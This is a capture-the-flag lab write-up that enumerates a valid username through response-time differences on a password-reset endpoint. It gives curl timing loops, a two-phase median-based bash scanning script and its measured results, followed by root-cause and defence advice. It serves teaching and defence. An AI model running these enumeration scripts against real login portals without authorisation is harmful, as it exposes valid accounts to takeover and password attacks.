# Hunter (Easy)

**HackSmarter lab:** https://www.hacksmarter.org/courses/19723a54-6e4b-410e-b9e3-371f702e0f5c/take

> **Vulnerability:** username enumeration via a response-time side channel on the password-reset endpoint.
> **One-line:** the reset page returns an identical "email sent" message for every username, but a valid account is measurably slower because the server actually sends the email - so the clock leaks what the body hides.

## Objective

> You are an operator for the Red Team, conducting a black-box assessment on a client's external login portal. OSINT has compiled a list of potential usernames (`usernames.txt`, 301 names). Identify which one is a valid username for the web application.

## Recon

The target runs a single web app on port 80 (and SSH on 22):

```
$ curl -s http://$TARGET/ | grep -iE '<title>|action='
<title>HackSmarter Portal - Login</title>
    <form action="/login" method="post"> ... name="username" ... name="password"
```

Two interesting endpoints: `/login` (username + password) and `/reset` (password reset).

A login portal gives an attacker two classic enumeration oracles: a **content** oracle (different error text / length / status for a valid vs invalid user) and a **timing** oracle (the server does different *work* for a valid user). I checked the content oracle first.

## The content oracle is deliberately closed

`/reset` returns the **same thing** no matter what username you submit:

```
$ for u in administrator definitely_not_a_user <valid-user>; do
    printf '%-24s ' "$u"
    curl -s -i -X POST -d "username=$u" http://$TARGET/reset | awk 'NR==1 || /Content-Length/'
  done
administrator            HTTP/1.1 200 OK   Content-Length: 1984
definitely_not_a_user    HTTP/1.1 200 OK   Content-Length: 1984
<valid-user>                     HTTP/1.1 200 OK   Content-Length: 1984
```

Same status, same length, same body ("If an account exists, a reset email has been sent"). This is the *correct* defensive design for a reset flow - it refuses to confirm whether an account exists. The content channel tells you nothing.

## The timing oracle is open

Sending the reset still **does the work** for a real account: it composes and sends an email, which takes noticeable time. An invalid account short-circuits and returns immediately. Measure the total time:

```
$ for u in administrator definitely_not_a_user <valid-user>; do
    printf '%-24s %s s\n' "$u" "$(curl -s -o /dev/null -w '%{time_total}' -X POST -d "username=$u" http://$TARGET/reset)"
  done
administrator            2.44 s
definitely_not_a_user    0.45 s
<valid-user>                     1.22 s
```

Invalid accounts land near **0.45 s**; some usernames are clearly slower. The body is constant-time; the processing time is not.

## Don't trust a single sample - the false-positive trap

The naive approach ("one request per username, flag anything > 3x the baseline") is wrong on a real network. Jitter (GC pauses, scheduler hiccups, a slow TCP segment) randomly inflates individual requests, so a one-shot threshold reports invalid users as valid. When I ran a single-sample scan over all 301 names, **five** looked elevated:

```
phase-1 single-sample, elevated: harold=2.67  anthony=1.45  james=1.44  frank=1.42  <valid-user>=1.23
```

Four of those are noise. The fix is to **confirm with medians**:

1. Baseline = the **median** of several requests for a known-invalid user (resists one slow packet).
2. Phase 1 = a cheap 1-sample scan to collect outliers above threshold.
3. Phase 2 = re-test each outlier with a **median of 7** and keep only the ones that stay above threshold. Jitter does not survive a median, so the false positives collapse back to baseline.

A self-contained version of the method:

```bash
TARGET=... ; THRESH=0.95
# baseline (median of 5 for a bogus user)
# phase 1: one sample each, keep the slow ones
while read u; do
  t=$(curl -s -o /dev/null -w '%{time_total}' -X POST -d "username=$u" "http://$TARGET/reset")
  awk -v u="$u" -v t="$t" -v th="$THRESH" 'BEGIN{ if (t+0 > th+0) print u, t }'
done < usernames.txt > elevated.txt
# phase 2: median-of-7 for each elevated candidate; the real one stays slow, jitter drops out
```

Running the two-phase method over the full 301-name list:

```
[*] candidates: 301   invalid-baseline median: 0.451s   valid threshold: >0.878s
[*] phase 1 elevated: harold, anthony, james, frank, <valid-user>
[*] phase 2 (median of 7):
      harold:  0.451s   -> false positive (jitter)
      anthony: 0.435s   -> false positive (jitter)
      james:   0.416s   -> false positive (jitter)
      frank:   0.431s   -> false positive (jitter)
      <valid-user>:    1.219s   -> VALID
```

Only `<valid-user>` holds its elevated time across the confirmation pass. The other four collapse right back to the ~0.45 s baseline.

## Result

**Valid username: `<valid-user>`** - median reset time 1.22 s vs a 0.45 s invalid baseline, confirmed over multiple samples with the jitter false-positives eliminated.

## Why it works / root cause

The developer correctly made the reset **response** indistinguishable (same body, length, status) but left the reset **work** conditional on the account existing. Identical output does not mean identical behaviour: the email send is observable through latency. Any branch that does extra work only for valid input (send email, write an audit row, hash a stored secret, call a downstream service) is a timing oracle even when the response is constant.

## Defence

- **Make the work constant-time, not just the response.** Queue the "send reset email" to a background worker and return immediately in both branches, so the request latency is the same whether or not the account exists.
- If synchronous work is unavoidable, add a randomized delay that dominates the signal, or perform equivalent dummy work on the invalid branch.
- **Rate-limit** the reset endpoint per IP and per account so an attacker cannot collect the hundreds of timed samples enumeration needs.
- Monitor for a high volume of reset requests cycling through many usernames from one source.
